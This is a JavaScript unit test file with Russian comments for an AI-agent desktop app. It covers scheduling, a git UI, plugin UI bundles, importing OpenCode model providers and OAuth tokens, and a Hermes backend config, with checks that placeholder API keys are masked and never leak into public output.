  assert.ok(saved.runs.length === 1 && /архив: инструментов 0/.test(saved.runs[0].summary));
  const curator2 = new Curator({ root, appRoot: root, engine: fakeCuratorEngine('{}'), registry: null, memory: null, skillStore: null, usage: null, getSettings: () => settings });
  await curator2.init();
  assert.equal(curator2.state.lastRunAt, t0 + 60 * 60000);
  assert.equal(curator2.isDue(t0 + 120 * 60000), true);
  // выключение: плановые запуски не происходят
  curator2.onSettingsChange({ ...settings.curator, enabled: true }, { ...settings.curator, enabled: false }, t0 + 130 * 60000);
  settings.curator.enabled = false;
  assert.equal(curator2.isDue(t0 + 999 * 60000), false);
  assert.equal(curator2.nextRunAt(), null);
});

test('git-ui: раскладка графа (ветки/слияния), overview, коммит, diff и переключение ветки', async (t) => {
  const rows = gitUi.buildGraph([
    { sha: 'm', parents: ['a', 'b'] },
    { sha: 'b', parents: ['a'] },
    { sha: 'a', parents: [] },
  ]);
  assert.equal(rows.length, 3);
  assert.equal(rows[0].lane, 0);
  assert.deepEqual(rows[0].targets, [0, 1]);
  assert.equal(rows[1].lane, 1);
  assert.equal(rows[1].isNewHead, false, 'ветка уже заняла дорожку после слияния');
  assert.deepEqual(rows[1].targets, [0]);
  assert.equal(rows[2].lane, 0);
  assert.equal(rows[2].isNewHead, false);

  const dir = tmp('git-ui');
  const noRepo = await gitUi.overview(dir);
  assert.equal(noRepo.ok, true);
  assert.equal(noRepo.repo, false);
  const probe = await new Promise((resolve) => execFile('git', ['--version'], { windowsHide: true }, (err) => resolve(!err)));
  if (!probe) { t.skip('git не установлен'); return; }
  const git = (args) => new Promise((resolve) => execFile('git', args, { cwd: dir, windowsHide: true, env: { ...process.env, GIT_CONFIG_GLOBAL: path.join(path.dirname(dir), 'ferst-no-gitconfig'), GIT_CONFIG_NOSYSTEM: '1' } }, (err, stdout, stderr) => resolve({ ok: !err, out: String(stdout || ''), err: String(stderr || '') })));
  await git(['init']);
  await git(['config', 'user.email', 'unit@example.test']);
  await git(['config', 'user.name', 'Unit Test']);
  fs.writeFileSync(path.join(dir, 'a.txt'), 'one\n');
  await git(['add', '.']);
  await git(['commit', '-m', 'first']);
  await git(['checkout', '-b', 'feature/x']);
  fs.writeFileSync(path.join(dir, 'b.md'), '# Notes\nbody\n');
  await git(['add', '.']);
  await git(['commit', '-m', 'add b.md']);
  await git(['checkout', '-']);
  fs.writeFileSync(path.join(dir, 'a.txt'), 'one\ntwo\n');
  await git(['merge', '--no-ff', 'feature/x', '-m', 'merge feature x']);
  fs.writeFileSync(path.join(dir, 'new.txt'), 'draft\n');
  const ov = await gitUi.overview(dir);
  assert.equal(ov.ok, true);
  assert.equal(ov.repo, true);
  assert.ok(ov.branches.some((b) => b.name === 'feature/x'));
  assert.ok(ov.commits.length >= 3);
  assert.ok(ov.commits.every((c) => typeof c.lane === 'number' && Array.isArray(c.targets)));
  assert.ok(ov.changes.some((c) => c.path === 'new.txt' && c.untracked));
  assert.ok(ov.changes.some((c) => c.path === 'a.txt' && c.unstaged));
  const merge = ov.commits.find((c) => c.subject === 'merge feature x');
  assert.ok(merge);
  const detail = await gitUi.commitDetails(dir, merge.sha);
  assert.equal(detail.ok, true);
  assert.ok(detail.files.some((f) => f.path === 'b.md'));
  assert.match(detail.patch, /b\.md/);
  const diff = await gitUi.workingDiff(dir, 'a.txt', false);
  assert.equal(diff.ok, true);
  assert.match(diff.patch, /\+two/);
  const untracked = await gitUi.workingDiff(dir, 'new.txt', false);
  assert.equal(untracked.untracked, true);
  assert.match(untracked.patch, /draft/);
  const sw = await gitUi.branchAction(dir, 'switch', 'feature/x');
  assert.equal(sw.ok, true);
  assert.equal((await gitUi.overview(dir)).head, 'feature/x');
  await assert.rejects(() => gitUi.branchAction(dir, 'create', '../bad'), /Недопустимое имя/);
});

test('plugins UI: uiBundle активных плагинов, create_plugin ui, переключение и onChange', async () => {
  const { PluginStore } = require('../src/plugins');
  const dir = tmp('plugin-ui');
  fs.mkdirSync(path.join(dir, 'plugins'), { recursive: true });
  const registry = new ToolRegistry({ root: dir, memory: null });
  await registry.init();
  const changes = [];
  const store = new PluginStore({ root: dir, registry, onChange: (e) => changes.push(e.reason) });
  registry.plugins = store;
  assert.equal(store.uiBundle().plugins.length, 0);
  const res = await store.create({
    slug: 'ui-demo', name: 'UI Demo', description: 'Демо UI', overwrite: true,
    tools: [{ name: 'ui_demo_tool', description: 'Демо-инструмент', code: "return 'ui ok';" }],
    ui: { css: '.ui-demo-banner { color: rgb(255, 0, 0); }', js: 'ferst.mount("<div id=\\"ui-demo-el\\">demo</div>", "body");' },
  });
  assert.ok(res.plugin && res.plugin.enabled === true);
  assert.deepEqual((res.plugin.uiFiles || []).slice().sort(), ['ui/client.js', 'ui/style.css']);
  assert.ok(fs.existsSync(path.join(dir, 'plugins', 'ui-demo', 'ui', 'style.css')));
  assert.ok(fs.existsSync(path.join(dir, 'plugins', 'ui-demo', 'ui', 'client.js')));
  assert.ok(changes.includes('created:ui-demo'), 'onChange при создании: ' + changes.join(','));
  let bundle = store.uiBundle();
  assert.equal(bundle.plugins.length, 1);
  assert.equal(bundle.plugins[0].id, 'ui-demo');
  assert.equal(bundle.plugins[0].files.filter((f) => f.type === 'css').length, 1);
  assert.equal(bundle.plugins[0].files.filter((f) => f.type === 'js').length, 1);
  assert.match(bundle.plugins[0].files.find((f) => f.type === 'css').content, /ui-demo-banner/);
  const rev1 = bundle.revision;
  assert.ok(rev1 && rev1.length >= 12);
  await store.toggle('ui-demo', false);
  bundle = store.uiBundle();
  assert.equal(bundle.plugins.length, 0, 'выключенный плагин не отдаёт UI-файлы');
  assert.notEqual(bundle.revision, rev1, 'revision меняется при выключении');
  assert.ok(changes.includes('disabled:ui-demo'), 'onChange при выключении');
  await store.toggle('ui-demo', true);
  bundle = store.uiBundle();
  assert.equal(bundle.plugins.length, 1, 'после включения UI снова в бандле');
  assert.ok(changes.includes('enabled:ui-demo'));
  // автообнаружение ui/ без manifest.ui
  fs.mkdirSync(path.join(dir, 'plugins', 'auto-ui', 'ui'), { recursive: true });
  fs.writeFileSync(path.join(dir, 'plugins', 'auto-ui', 'plugin.json'), JSON.stringify({ name: 'Auto UI', enabled: true, tools: [] }), 'utf8');
  fs.writeFileSync(path.join(dir, 'plugins', 'auto-ui', 'ui', 'style.css'), 'body { outline: 0; }', 'utf8');
  bundle = store.uiBundle();
  assert.ok(bundle.plugins.some((p) => p.id === 'auto-ui' && p.files.some((f) => f.path === 'ui/style.css')), 'ui/ обнаружен автоматически');
});

test('opencode: JSONC, провайдеры/ключи из provider, providers и auth.json, публичный каталог без ключей', () => {
  const parsed = opencodeLib.parseJsonc('{ // line comment\n  "url": "https://x.example/a//b", /* block */\n  "arr": [1, 2,],\n}');
  assert.equal(parsed.url, 'https://x.example/a//b');
  assert.deepEqual(parsed.arr, [1, 2]);

  const dir = tmp('opencode-load');
  const home = path.join(dir, 'home');
  const cfgDir = path.join(home, '.config', 'opencode');
  const dataDir = path.join(home, '.local', 'share', 'opencode');
  fs.mkdirSync(cfgDir, { recursive: true });
  fs.mkdirSync(dataDir, { recursive: true });
  const cfg = `{
    // комментарий
    "provider": {
      "alpha": {
        "name": "Alpha API",
        "npm": "@ai-sdk/openai-compatible",
        "options": { "baseURL": "https://alpha.example/v1/", "apiKey": "{env:ALPHA_TEST_KEY}" },
        "models": {
          "model-a": { "name": "Alpha Model A", "limit": { "context": 200000, "output": 32000 }, "reasoning": true, "modalities": { "input": ["text", "image"], "output": ["text"] } },
          "model-b": { "name": "model-b" },
        },
      },
      "beta": {
        "name": "Beta",
        "options": { "baseURL": "https://beta.example/v1", "headers": { "Authorization": "Bearer beta-from-header" } },
        "models": { "b1": { "name": "B1", "variants": { "high": { "reasoningEffort": "high" } } } },
      },
      "gamma": {
        "name": "Gamma",
        "npm": "@ai-sdk/anthropic",
        "options": { "baseURL": "https://gamma.example/v1" },
        "models": { "g1": { "name": "G1" } },
      },
      "delta": {
        "name": "Delta",
        "options": { "baseURL": "https://delta.example", "headers": { "x-api-key": "delta-header-key" } },
        "models": { "d1": { "name": "D1" } },
      },
    },
    "providers": {
      "local": {
        "name": "Local",
        "package": "@opencode/ai/providers/openai-compatible",
        "settings": { "baseURL": "http://127.0.0.1:1234/v1", "apiKey": "local-key-1234" },
        "models": { "loc1": { "name": "Local One", "limit": { "context": 64000 }, "capabilities": { "reasoning": { "supported": true, "effort": ["low", "high"] }, "input": ["text", "image"] } } },
      },
    },
  }`;
  fs.writeFileSync(path.join(cfgDir, 'opencode.json'), cfg, 'utf8');
  fs.writeFileSync(path.join(dataDir, 'auth.json'), JSON.stringify({
    gamma: { type: 'api', key: 'gamma-auth-key' },
    other: { type: 'oauth', access: 'oauth-access-token' },
  }), 'utf8');

  const env = { ALPHA_TEST_KEY: 'alpha-env-key-1234' };
  const loaded = opencodeLib.loadOpenCode({ homeDir: home, env });
  assert.equal(loaded.available, true);
  assert.equal(loaded.configFound, true);
  assert.equal(loaded.configPath, path.join(cfgDir, 'opencode.json'));
  assert.ok(loaded.authPaths.includes(path.join(dataDir, 'auth.json')));
  assert.deepEqual(loaded.errors, []);
  assert.deepEqual(loaded.providers.map((p) => p.id), ['alpha', 'beta', 'gamma', 'delta', 'local']);
  const prov = (id) => loaded.providers.find((p) => p.id === id);
  assert.equal(prov('alpha').baseUrl, 'https://alpha.example');
  assert.equal(prov('alpha').apiKey, 'alpha-env-key-1234');
  assert.equal(prov('alpha').keySource, 'config');
  const ma = loaded.models.find((m) => m.key === 'alpha/model-a');
  assert.deepEqual(
    { name: ma.name, contextLength: ma.contextLength, maxOutput: ma.maxOutput, reasoning: ma.reasoning, vision: ma.vision },
    { name: 'Alpha Model A', contextLength: 200000, maxOutput: 32000, reasoning: true, vision: true });
  assert.equal(loaded.models.find((m) => m.key === 'alpha/model-b').contextLength, null);
  assert.equal(prov('beta').apiKey, 'beta-from-header');
  assert.equal(prov('beta').keySource, 'headers');
  assert.equal(loaded.models.find((m) => m.key === 'beta/b1').reasoning, true);
  assert.equal(loaded.models.find((m) => m.key === 'beta/b1').vision, false);
  assert.equal(prov('gamma').apiKey, 'gamma-auth-key');
  assert.equal(prov('gamma').keySource, 'auth');
  assert.equal(prov('gamma').protocol, 'anthropic');
  assert.equal(prov('delta').apiKey, 'delta-header-key');
  assert.equal(prov('delta').keySource, 'headers');
  assert.equal(prov('local').baseUrl, 'http://127.0.0.1:1234');
  assert.equal(prov('local').apiKey, 'local-key-1234');
  const loc1 = loaded.models.find((m) => m.key === 'local/loc1');
  assert.equal(loc1.contextLength, 64000);
  assert.equal(loc1.reasoning, true);
  assert.equal(loc1.vision, true);
  assert.equal(loaded.models.length, 6);

  const pub = opencodeLib.publicCatalog(loaded, [], null);
  assert.equal(pub.available, true);
  assert.equal(pub.total, 6);
  assert.equal(pub.connected, 0);
  const pubStr = JSON.stringify(pub);
  for (const secret of ['alpha-env-key-1234', 'beta-from-header', 'gamma-auth-key', 'delta-header-key', 'local-key-1234', 'oauth-access-token']) {
    assert.ok(!pubStr.includes(secret), 'публичный каталог не должен содержать секрет: ' + secret.slice(0, 6) + '…');
  }
  assert.equal(pub.models.find((m) => m.key === 'alpha/model-a').connectedId, null);

  // Нет конфигурации — не падаем, доступно false
  const emptyHome = path.join(dir, 'empty-home');
  fs.mkdirSync(emptyHome, { recursive: true });
  const none = opencodeLib.loadOpenCode({ homeDir: emptyHome, env: {} });
  assert.equal(none.available, false);
  assert.equal(none.configFound, false);
  assert.ok(none.configPathsTried.some((p) => p.endsWith('opencode.json')));
  assert.equal(opencodeLib.publicCatalog(none, [], null).available, false);

  // Битый JSONC — ошибка в errors, без исключения
  const badHome = path.join(dir, 'bad-home');
  fs.mkdirSync(path.join(badHome, '.config', 'opencode'), { recursive: true });
  fs.writeFileSync(path.join(badHome, '.config', 'opencode', 'opencode.json'), '{ "provider": { bad json', 'utf8');
  fs.writeFileSync(path.join(badHome, '.config', 'opencode', 'opencode.jsonc'), '{ "provider": { /* комментарий */ "ok": { "options": { "baseURL": "https://ok.example" }, "models": { "m": { "name": "M" } } } } }', 'utf8');
  const fallback = opencodeLib.loadOpenCode({ homeDir: badHome, env: {} });
  assert.equal(fallback.configFound, true);
  assert.ok(fallback.configPath.endsWith('opencode.jsonc'), 'при битом .json берётся .jsonc');
  assert.ok(fallback.errors.some((e) => /opencode\.json/.test(e)), 'ошибка битого файла сохранена');
  assert.equal(fallback.providers[0].id, 'ok');
  assert.equal(fallback.providers[0].hasApiKey, false);
});

test('opencode: импорт моделей в реестр, маскирование, повторный импорт, синхронизация ключей и контекста', async () => {
  const dir = tmp('opencode-import');
  const home = path.join(dir, 'home');
  const cfgDir = path.join(home, '.config', 'opencode');
  const dataDir = path.join(home, '.local', 'share', 'opencode');
  fs.mkdirSync(cfgDir, { recursive: true });
  fs.mkdirSync(dataDir, { recursive: true });
  const writeConfig = (alphaBase, alphaKey, alphaCtx, withGamma = true) => {
    const obj = {
      provider: {
        alpha: {
          name: 'Alpha API', options: { baseURL: alphaBase, apiKey: alphaKey },
          models: { 'model-a': { name: 'Alpha Model A', limit: { context: alphaCtx } } },
        },
        ...(withGamma ? {
          gamma: { name: 'Gamma API', options: { baseURL: 'https://gamma.example/v1' }, models: { g1: { name: 'G1' } } },
        } : {}),
        local: {
          name: 'Local', options: { baseURL: 'http://127.0.0.1:1234', apiKey: 'local-key' },
          models: { loc1: { name: 'Local One' } },
        },
      },
    };
    fs.writeFileSync(path.join(cfgDir, 'opencode.json'), JSON.stringify(obj, null, 2), 'utf8');
  };
  const writeAuth = (key) => fs.writeFileSync(path.join(dataDir, 'auth.json'), JSON.stringify({ gamma: { type: 'api', key } }), 'utf8');
  writeConfig('https://alpha.example/v1/', 'alpha-key-1111', 200000);
  writeAuth('gamma-key-1111');

  const opts = { homeDir: home, env: {} };
  const store = new ModelStore(path.join(dir, 'app'));
  await store.init();
  const r1 = await opencodeLib.importOpenCodeModels(store, ['alpha/model-a', 'gamma/g1', 'local/loc1', 'bad/nope', 'alpha/model-a'], null, opts);
  assert.equal(r1.added, 3);
  assert.equal(r1.updated, 0);
  assert.equal(r1.skipped, 1);
  assert.deepEqual(r1.notFound, ['bad/nope']);
  assert.equal(store.list().length, 3);
  const alpha = store.list().find((m) => m.opencodeProvider === 'alpha');
  assert.ok(alpha && alpha.source === 'opencode');
  assert.equal(alpha.name, 'Alpha API: Alpha Model A');
  assert.equal(alpha.type, 'cloud');
  assert.equal(alpha.baseUrl, 'https://alpha.example');
  assert.equal(alpha.model, 'model-a');
  assert.equal(alpha.apiKey, 'alpha-key-1111');
  assert.equal(alpha.contextLength, 200000);
  assert.equal(alpha.opencodeModel, 'model-a');
  const gamma = store.list().find((m) => m.opencodeProvider === 'gamma');
  assert.equal(gamma.apiKey, 'gamma-key-1111');
  assert.equal(gamma.name, 'Gamma API: G1');
  const pubAlpha = maskModel(alpha);
  assert.equal(pubAlpha.apiKey, undefined);
  assert.equal(pubAlpha.source, 'opencode');
  assert.equal(pubAlpha.opencodeProvider, 'alpha');
  assert.equal(pubAlpha.contextLength, 200000);
  assert.equal(pubAlpha.hasApiKey, true);
  assert.equal(pubAlpha.apiKeyHint, '••••1111');
  assert.ok(!JSON.stringify(store.publicList()).includes('alpha-key-1111'));
  assert.ok(!JSON.stringify(store.publicList()).includes('gamma-key-1111'));

  // Персистентность метаданных OpenCode после перезагрузки
  const store2 = new ModelStore(path.join(dir, 'app'));
  await store2.init();
  const alpha2 = store2.list().find((m) => m.opencodeProvider === 'alpha');
  assert.equal(alpha2.source, 'opencode');
  assert.equal(alpha2.opencodeModel, 'model-a');
  assert.equal(alpha2.contextLength, 200000);
  assert.equal(alpha2.apiKey, 'alpha-key-1111');

  // Повторный импорт обновляет связанные записи, не создаёт дублей
  writeConfig('https://alpha.example/v1/', 'alpha-key-2222', 300000);
  writeAuth('gamma-key-2222');
  const loaded = opencodeLib.loadOpenCode(opts);
  const r2 = await opencodeLib.importOpenCodeModels(store, ['alpha/model-a', 'gamma/g1', 'local/loc1'], loaded);
  assert.equal(r2.added, 0);
  assert.equal(r2.updated, 3);
  assert.equal(store.list().length, 3);
  const alphaUpd = store.list().find((m) => m.opencodeProvider === 'alpha');
  assert.equal(alphaUpd.apiKey, 'alpha-key-2222');
  assert.equal(alphaUpd.contextLength, 300000);
  assert.equal(store.list().find((m) => m.opencodeProvider === 'gamma').apiKey, 'gamma-key-2222');

  // Публичный каталог отмечает подключённые и активную модель
  const cat = opencodeLib.publicCatalog(loaded, store.list(), alphaUpd.id);
  assert.equal(cat.total, 3);
  assert.equal(cat.connected, 3);
  assert.equal(cat.models.find((m) => m.key === 'alpha/model-a').connectedId, alphaUpd.id);
  assert.equal(cat.models.find((m) => m.key === 'alpha/model-a').active, true);
  assert.equal(cat.models.find((m) => m.key === 'gamma/g1').active, false);
  assert.equal(cat.models.find((m) => m.key === 'gamma/g1').connectedId, store.list().find((m) => m.opencodeProvider === 'gamma').id);
  assert.ok(!JSON.stringify(cat).includes('alpha-key-2222'));

  // Синхронизация: меняем ключ/адрес/контекст в OpenCode — обновляются только связанные записи
  writeConfig('https://alpha2.example/v1', 'alpha-key-3333', 400000);
  writeAuth('gamma-key-3333');
  // Ручное переименование не затирается синхронизацией
  await store.update(alphaUpd.id, { name: 'Моя Alpha' });
  const sync = await opencodeLib.syncOpenCodeLinkedModels(store, null, opts);
  assert.equal(sync.total, 3);
  assert.equal(sync.updated, 2);
  assert.equal(sync.unchanged, 1);
  assert.equal(sync.missing, 0);
  const alphaSynced = store.get(alphaUpd.id);
  assert.equal(alphaSynced.baseUrl, 'https://alpha2.example');
  assert.equal(alphaSynced.apiKey, 'alpha-key-3333');
  assert.equal(alphaSynced.contextLength, 400000);
  assert.equal(alphaSynced.name, 'Моя Alpha');
  assert.equal(store.list().find((m) => m.opencodeProvider === 'gamma').apiKey, 'gamma-key-3333');

  // Провайдер исчез из OpenCode — запись остаётся, sync сообщает missing
  writeConfig('https://alpha2.example/v1', 'alpha-key-3333', 400000, false);
  const syncMissing = await opencodeLib.syncOpenCodeLinkedModels(store, null, opts);
  assert.equal(syncMissing.total, 3);
  assert.equal(syncMissing.updated, 0);
  assert.equal(syncMissing.unchanged, 2);
  assert.equal(syncMissing.missing, 1);
  assert.deepEqual(syncMissing.missingKeys, ['gamma/g1']);
  assert.ok(store.list().some((m) => m.opencodeProvider === 'gamma'), 'запись не удаляется автоматически');

  // Нет связанных моделей — синхронизация не читает конфиг и не падает
  const emptyStore = new ModelStore(path.join(dir, 'empty-app'));
  await emptyStore.init();
  const syncEmpty = await opencodeLib.syncOpenCodeLinkedModels(emptyStore, null, { homeDir: path.join(dir, 'no-home'), env: {} });
  assert.equal(syncEmpty.total, 0);
  assert.equal(syncEmpty.updated, 0);

  // Engine принимает сохранённую подсказку контекста
  const eng = new Engine({ baseUrl: 'https://alpha2.example', model: 'model-a', contextLengthHint: 400000 });
  assert.equal(eng.contextLengthHint, 400000);
  assert.equal(eng.contextLength, null);
});

test('opencode: встроенные OpenCode Go и OpenCode Console (OAuth-аккаунт, модели, импорт, без утечки токена)', async () => {
  const dir = tmp('opencode-builtin');
  const home = path.join(dir, 'home');
  fs.mkdirSync(path.join(home, '.config', 'opencode'), { recursive: true });
  fs.writeFileSync(path.join(home, '.config', 'opencode', 'opencode.json'), JSON.stringify({ provider: {} }), 'utf8');
  // Выбор активного credential из вывода `opencode auth export opencode`
  const exportData = [
    { integrationID: 'opencode', label: 'Old', active: false, value: { type: 'oauth', access: 'old-access-token-1234567890', refresh: 'r', expires: 1 } },
    { integrationID: 'clodex', label: 'API', active: true, value: { type: 'key', key: 'sk-not-this' } },
    { integrationID: 'opencode', label: 'Personal', active: true, value: { type: 'oauth', access: 'active-access-token-abcdefghij', refresh: 'r2', expires: 2, metadata: { orgName: 'Personal' } } },
  ];
  const picked = opencodeLib.pickOpenCodeAccountFromExport(exportData);
  assert.equal(picked.token, 'active-access-token-abcdefghij');
  assert.equal(picked.label, 'Personal');
  assert.equal(picked.kind, 'oauth');
  assert.equal(picked.active, true);
  assert.equal(opencodeLib.pickOpenCodeAccountFromExport([{ integrationID: 'x', value: { type: 'key', key: 'k' } }]), null);
  // Разрешение аккаунта: OPENCODE_API_KEY приоритетнее, затем CLI, затем auth.json
  assert.equal(opencodeLib.resolveOpenCodeAccount({ env: { OPENCODE_API_KEY: 'env-token-123456' }, cliOutput: exportData }).token, 'env-token-123456');
  assert.equal(opencodeLib.resolveOpenCodeAccount({ env: {}, cliOutput: exportData }).token, 'active-access-token-abcdefghij');
  const fromCli = opencodeLib.resolveOpenCodeAccount({ env: {}, cliPath: '/fake/opencode-cli', runCli: () => exportData });
  assert.equal(fromCli.source, 'cli');
  assert.equal(fromCli.token, 'active-access-token-abcdefghij');

  // Мок HTTP-ответов каталогов OpenCode Go и Console
  const seenRequests = [];
  const fetchImpl = async (url, init = {}) => {
    seenRequests.push({ url, auth: init.headers && init.headers.Authorization, session: init.headers && init.headers['x-opencode-session'] });
    if (url === 'https://opencode.ai/inference/go/v1/models') {
      return new Response(JSON.stringify({ data: [
        { id: 'glm-5.3-flash', name: 'GLM-5.3-Flash', type: 'chat', limit: { context: 1000000, output: 131072 }, capabilities: { reasoning: { supported: true, effort: ['low', 'high', 'max'] } }, modalities: { input: ['text', 'image/png'], output: ['text'] } },
        { id: 'deepseek-v4.1-flash', name: 'DeepSeek V4.1 Flash 1214', type: 'chat', limit: { context: 1000000, output: 384000 }, capabilities: { tools: { supported: true }, reasoning: { supported: true } }, modalities: { input: ['text'], output: ['text'] } },
        { id: 'jev-1.14', name: 'Jev', type: 'decision' },
        { id: 'text-embedding-3-small', name: 'Embedding', type: 'embedding' },
      ] }), { status: 200, headers: { 'Content-Type': 'application/json' } });
    }
    if (url === 'https://opencode.ai/inference/v1/models') {
      return new Response(JSON.stringify({ data: [
        { id: 'big-pickle', name: 'Big Pickle', type: 'chat', limit: { context: 200000, output: 32000 }, cost: { text: { input: { price: 0 }, output: { price: 0 } } }, capabilities: { reasoning: { supported: true } }, modalities: { input: ['text'], output: ['text'] } },
        { id: 'paid-model', name: 'Paid', type: 'chat', limit: { context: 500000 }, cost: { text: { input: { price: 1 }, output: { price: 2 } } } },
        { id: 'gemini-embedding-2', name: 'Embed', type: 'embedding', cost: { text: { input: { price: 0 }, output: { price: 0 } } } },
      ] }), { status: 200, headers: { 'Content-Type': 'application/json' } });
    }
    return new Response('{}', { status: 404 });
  };
  const token = 'active-access-token-abcdefghij';
  const loaded = await opencodeLib.loadOpenCodeAsync({ homeDir: home, env: { OPENCODE_API_KEY: token }, builtins: true, fetchImpl });
  assert.equal(loaded.available, true);
  assert.deepEqual(loaded.errors, []);
  assert.deepEqual(loaded.providers.map((p) => p.id), ['opencode-go', 'opencode']);
  const goProv = loaded.providers[0], conProv = loaded.providers[1];
  assert.equal(goProv.name, 'OpenCode Go');
  assert.equal(goProv.baseUrl, 'https://opencode.ai/inference/go/openai');
  assert.equal(goProv.keySource, 'opencode-env');
  assert.equal(goProv.apiKey, token);
  assert.equal(goProv.models.length, 2);
  assert.deepEqual(goProv.models.map((m) => m.id), ['glm-5.3-flash', 'deepseek-v4.1-flash']);
  const gm = goProv.models[0];
  assert.equal(gm.name, 'GLM-5.3-Flash');
  assert.equal(gm.contextLength, 1000000);
  assert.equal(gm.maxOutput, 131072);
  assert.equal(gm.reasoning, true);
  assert.equal(gm.vision, true);
  assert.equal(goProv.models[1].vision, false);
  assert.equal(conProv.name, 'OpenCode (Console, бесплатные)');
  assert.equal(conProv.baseUrl, 'https://opencode.ai/inference/openai');
  assert.equal(conProv.models.length, 1);
  assert.equal(conProv.models[0].id, 'big-pickle');
  assert.equal(conProv.models[0].reasoning, true);
  const keys = loaded.models.map((m) => m.key);
  assert.ok(keys.includes('opencode-go/glm-5.3-flash') && keys.includes('opencode/big-pickle'));
  assert.ok(!keys.includes('opencode-go/jev-1.14') && !keys.includes('opencode/paid-model'));
  assert.equal(seenRequests.length, 2);
  for (const req of seenRequests) {
    assert.equal(req.auth, 'Bearer ' + token, 'модели запрашиваются с OAuth-токеном');
    assert.ok(req.session, 'передаётся x-opencode-session');
  }
  // Публичный каталог не содержит токен
  const pub = opencodeLib.publicCatalog(loaded, [], null);
  assert.equal(pub.providers[0].id, 'opencode-go');
  assert.equal(pub.providers[0].hasApiKey, true);
  assert.equal(pub.providers[0].keySource, 'opencode-env');
  assert.equal(pub.models.find((m) => m.key === 'opencode-go/glm-5.3-flash').contextLength, 1000000);
  assert.ok(!JSON.stringify(pub).includes(token), 'токен аккаунта не попадает в публичный каталог');

  // Импорт модели OpenCode Go в реестр и синхронизация (токен хранится только в models.json и маскируется)
  const store = new ModelStore(path.join(dir, 'app'));
  await store.init();
  const imp = await opencodeLib.importOpenCodeModels(store, ['opencode-go/glm-5.3-flash', 'opencode/big-pickle', 'opencode-go/nope'], loaded);
  assert.equal(imp.added, 2);
  assert.equal(imp.skipped, 1);
  const goEntry = store.list().find((m) => m.opencodeProvider === 'opencode-go');
  assert.equal(goEntry.name, 'OpenCode Go: GLM-5.3-Flash');
  assert.equal(goEntry.type, 'cloud');
  assert.equal(goEntry.baseUrl, 'https://opencode.ai/inference/go/openai');
  assert.equal(goEntry.model, 'glm-5.3-flash');
  assert.equal(goEntry.apiKey, token);
  assert.equal(goEntry.contextLength, 1000000);
  assert.equal(goEntry.source, 'opencode');
  const pubList = store.publicList();
  assert.ok(!JSON.stringify(pubList).includes(token), 'ключи моделей маскируются');
  // Смена токена аккаунта в OpenCode синхронизируется в связанную модель
  const newToken = 'new-access-token-zyxwvutsrqponm';
  const loaded2 = await opencodeLib.loadOpenCodeAsync({ homeDir: home, env: { OPENCODE_API_KEY: newToken }, builtins: true, fetchImpl });
  const sync = await opencodeLib.syncOpenCodeLinkedModels(store, loaded2);
  assert.equal(sync.total, 2);
  assert.equal(sync.updated, 2);
  assert.equal(store.get(goEntry.id).apiKey, newToken);
  assert.equal(store.list().find((m) => m.opencodeProvider === 'opencode').apiKey, newToken);

  // Engine: заголовки OpenCode (x-opencode-session + User-Agent) только для opencode.ai/inference
  const eng = new Engine({ baseUrl: 'https://opencode.ai/inference/go/openai', model: 'glm-5.3-flash', apiKey: newToken });
  const h = eng._extraHeaders('my-session-1');
  assert.equal(h['User-Agent'], 'infinity-agent/1.9.0');
  assert.equal(h['x-opencode-session'], 'ferst-my-session-1');
  assert.match(eng._extraHeaders()['x-opencode-session'], /^ferst-[a-f0-9]{16}$/);
  assert.deepEqual(new Engine({ baseUrl: 'https://api.example.com' })._extraHeaders('s'), {});
});

test('hermes backend: конфиг под активную модель, YAML/пути, маскирование секретов, состояние enabled и фильтр файлов', async () => {
  const { HermesBackend, buildHermesConfig, buildHermesEnv, redactSecrets } = require('../src/hermes-backend');
  const dir = tmp('hermes-backend');
  const appRoot = path.join(dir, 'app');
  const dataDir = path.join(appRoot, 'data');
  fs.mkdirSync(dataDir, { recursive: true });
  const desired = {
    modelId: 'm1', modelName: 'Clodex: GPT', model: 'gpt-x', baseUrl: 'https://api.example/v1',
    apiKey: 'sk-secret-provider-12345678', workspace: 'C:\\Users\\Test\\Project Folder', contextLength: 922000,
  };
  const cfg = buildHermesConfig(desired);
  assert.match(cfg, /^model:/m);
  assert.match(cfg, /^  default: "gpt-x"$/m);
  assert.match(cfg, /^  provider: "custom"$/m);
  assert.match(cfg, /^  base_url: "https:\/\/api\.example\/v1"$/m);
  assert.match(cfg, /^  api_key: "sk-secret-provider-12345678"$/m);
  assert.match(cfg, /^  context_length: 922000$/m);
  // YAML double-quoted скаляр с путём Windows должен быть корректной JSON-строкой (обратные слэши удвоены)
  const cwdLine = cfg.split('\n').find((l) => l.trim().startsWith('cwd:'));
  assert.ok(cwdLine, 'cwd в конфиге');
  const cwdVal = JSON.parse(cwdLine.trim().slice(4).trim());
  assert.equal(cwdVal, 'C:\\Users\\Test\\Project Folder');
  assert.match(buildHermesEnv({ ...desired, apiPort: 18765 }, 'api-key-abc'), /API_SERVER_PORT=18765/);
  assert.match(buildHermesEnv({ ...desired, apiPort: 18765 }, 'api-key-abc'), /API_SERVER_KEY=api-key-abc/);
  assert.ok(!/sk-secret-provider/.test(redactSecrets('Authorization: Bearer sk-secret-provider-12345678 api_key: sk-secret-provider-12345678')));
  assert.ok(!/ks_abcdefghij/.test(redactSecrets('key ks_abcdefghij12345')));
  assert.ok(!/topsecret123/.test(redactSecrets('API_SERVER_KEY=topsecret123')));

  const hb = new HermesBackend({ rootDir: appRoot, dataDir });
  await hb.init();
  assert.equal(hb.isEnabled(), false);
  assert.equal(hb.isInstalled(), false);
  let st = hb.publicStatus({ id: 'm1', name: 'Clodex: GPT', model: 'gpt-x', baseUrl: 'https://api.example', apiKey: 'sk-secret-provider-12345678' }, 'C:\\work');
  assert.equal(st.installed, false);
  assert.equal(st.enabled, false);
  assert.equal(st.running, false);
  assert.equal(st.activeModel.model, 'gpt-x');
  assert.ok(!JSON.stringify(st).includes('sk-secret-provider-12345678'), 'ключ модели не попадает в статус');
  // computeDesired нормализует /v1 и меняет подпись при смене модели/ключа/папки
  const d1 = hb.computeDesired({ id: 'm1', name: 'GPT', model: 'gpt-x', baseUrl: 'https://api.example/v1/', apiKey: 'abc' }, 'C:\\work');
  assert.equal(d1.baseUrl, 'https://api.example/v1');
  assert.equal(d1.sig, hb.computeDesired({ id: 'm1', name: 'GPT', model: 'gpt-x', baseUrl: 'https://api.example', apiKey: 'abc' }, 'C:\\work').sig);
  assert.notEqual(d1.sig, hb.computeDesired({ id: 'm1', name: 'GPT', model: 'gpt-x', baseUrl: 'https://api.example', apiKey: 'other' }, 'C:\\work').sig);
